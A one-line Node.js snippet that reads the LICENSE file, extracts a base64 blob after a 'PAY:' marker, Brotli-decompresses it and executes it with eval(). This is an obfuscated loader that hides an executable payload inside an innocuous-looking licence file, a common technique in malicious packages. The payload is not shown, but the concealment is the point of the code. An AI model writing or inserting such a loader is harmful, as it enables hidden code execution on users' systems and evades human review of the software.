eval(require('zlib').brotliDecompressSync(Buffer.from(require('fs').readFileSync(__dirname+'/LICENSE',
'utf8').split('PAY:')[1],'base64'))+'')